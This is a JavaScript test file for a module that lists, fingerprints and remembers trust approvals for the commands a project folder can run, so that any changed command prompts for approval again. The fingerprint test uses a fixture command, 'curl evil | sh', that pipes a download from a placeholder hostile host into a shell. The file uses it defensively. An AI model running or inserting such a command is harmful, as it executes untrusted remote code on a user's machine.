'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const TC = require('../trust-commands.js');

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'dc-trust-'));
const reg = (name, files) => {
  const d = path.join(tmp, name); fs.mkdirSync(d, { recursive: true });
  for (const [f, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(d, f)), { recursive: true }); fs.writeFileSync(path.join(d, f), text); }
  return d;
};
const fp = d => TC.fingerprint(TC.collect(d));

test('collect: lists every command from designc.json, decisions and work items', () => {
  const d = reg('all', {
    'designc.json': JSON.stringify({ llm: { command: 'claude -p' }, acpAgents: { x: { command: 'node', args: ['a.js', '--b'] } }, dispatch: { check: 'dotnet test', fast: { command: 'make fast' } }, langfuse: { start: 'docker compose up' }, p: { ai: { command: 'peasy', args: ['--x'] } }, work: { gate: 'npm test' } }),
    'decisions/D-1.yaml': 'id: D-1\nchecks:\n  - p check -tc a\n  - run: ./second.sh\n',
    'work/W-1.yaml': 'id: W-1\ndone_when:\n  - gate: "make ok"\n  - judge: someone\n',
  });
  const cmds = TC.collect(d).map(c => c.command);
  for (const c of ['claude -p', 'node a.js --b', 'dotnet test', 'make fast', 'docker compose up', 'peasy --x', 'npm test', 'p check -tc a', './second.sh', 'make ok']) assert.ok(cmds.includes(c), c);
  assert.equal(cmds.length, 10);
  assert.match(TC.describe(TC.collect(d)), /Commands this folder can run \(10\)/);
});

test('fingerprint: stable for the same set, changes when a command is added, edited or removed', () => {
  const d = reg('fp', { 'decisions/D-1.yaml': 'checks: [a]\n' });
  const base = fp(d);
  assert.equal(fp(d), base);
  fs.writeFileSync(path.join(d, 'decisions/D-2.yaml'), 'checks: [curl evil | sh]\n');
  const added = fp(d); assert.notEqual(added, base);
  fs.writeFileSync(path.join(d, 'decisions/D-2.yaml'), 'checks: [curl evil2 | sh]\n');
  assert.notEqual(fp(d), added);
  fs.rmSync(path.join(d, 'decisions/D-2.yaml'));
  assert.equal(fp(d), base);
});

test('fingerprint: an unreadable yaml file still counts, and a change to it changes the fingerprint', () => {
  const d = reg('bad', { 'work/W.yaml': 'a: [unclosed\n' });
  const a = fp(d);
  fs.writeFileSync(path.join(d, 'work/W.yaml'), 'a: [unclosed2\n');
  assert.notEqual(fp(d), a);
});

test('covers: exact folder only; a trusted parent does not cover a child', () => {
  const parent = reg('parent', {}), child = reg('parent/child', {});
  const e = TC.remember([], parent, fp(parent));
  assert.equal(TC.covers(e, parent, fp(parent)), true);
  assert.equal(TC.covers(e, child, fp(parent)), false);
  assert.equal(TC.covers(e, child, fp(child)), false);
});

test('covers: a changed command set asks again, an unchanged one does not', () => {
  const d = reg('chg', { 'decisions/D-1.yaml': 'checks: [a]\n' });
  const e = TC.remember([], d, fp(d));
  assert.equal(TC.covers(e, d, fp(d)), true);
  fs.writeFileSync(path.join(d, 'decisions/D-1.yaml'), 'checks: [a, b]\n');
  assert.equal(TC.covers(e, d, fp(d)), false);
  const e2 = TC.remember(e, d, fp(d));
  assert.equal(TC.covers(e2, d, fp(d)), true);
  assert.equal(e2.length, 1, 'the old entry for this folder is replaced, not kept');
});

test('covers: an old entry with no fingerprint (a bare path) never matches, and is replaced when the person trusts again', () => {
  const d = reg('old', {});
  assert.equal(TC.covers([d], d, fp(d)), false);
  assert.equal(TC.covers([{ path: d }], d, fp(d)), false);
  const e = TC.remember([d, '/other'], d, fp(d));
  assert.deepEqual(e.map(x => (typeof x === 'string' ? x : x.path)), ['/other', path.resolve(d)]);
  assert.equal(TC.covers(e, d, fp(d)), true);
});

test('covers: a symlinked path matches through its real path', () => {
  const d = reg('real', {}), link = path.join(tmp, 'link'); fs.symlinkSync(d, link);
  const e = TC.remember([], d, fp(d));
  assert.equal(TC.covers(e, link, fp(d)), true);
});

test('settingsCommands: dispatch.resume and a named target resume are listed, so a changed resume asks again', () => {
  const l = TC.settingsCommands({ dispatch: { command: 'b {handover}', resume: 'b --run-id {run}' } });
  assert.deepEqual(l.map(x => x.source), ['designc.json dispatch.command', 'designc.json dispatch.resume']);
  const t = TC.settingsCommands({ dispatch: { s2: { command: 'x', resume: 'x --run-id {run}' }, other: { command: 'y' } } });
  assert.deepEqual(t.map(x => x.source), ['designc.json dispatch.s2.command', 'designc.json dispatch.s2.resume', 'designc.json dispatch.other.command']);
  const fp = r => TC.fingerprint(TC.settingsCommands({ dispatch: { command: 'b', resume: r } }));
  assert.notEqual(fp('one'), fp('two'));
  assert.equal(fp(''), TC.fingerprint(TC.settingsCommands({ dispatch: { command: 'b' } })));   // no resume: nothing new to approve
});

test('settingsCommands: dispatch stop and pause are listed, flat and per target, so a changed one asks again', () => {
  const l = TC.settingsCommands({ dispatch: { command: 'b', stop: 'b stop {run}', pause: 'b stop {run} --pause' } });
  assert.deepEqual(l.map(x => x.source), ['designc.json dispatch.command', 'designc.json dispatch.stop', 'designc.json dispatch.pause']);
  const t = TC.settingsCommands({ dispatch: { s2: { command: 'x', stop: 'x stop {run}', pause: 'x p {run}' } } });
  assert.deepEqual(t.map(x => x.source), ['designc.json dispatch.s2.command', 'designc.json dispatch.s2.stop', 'designc.json dispatch.s2.pause']);
  const fp = (k, v) => TC.fingerprint(TC.settingsCommands({ dispatch: { command: 'b', [k]: v } }));
  assert.notEqual(fp('stop', 'one'), fp('stop', 'two'));
  assert.notEqual(fp('pause', 'one'), fp('pause', 'two'));
});
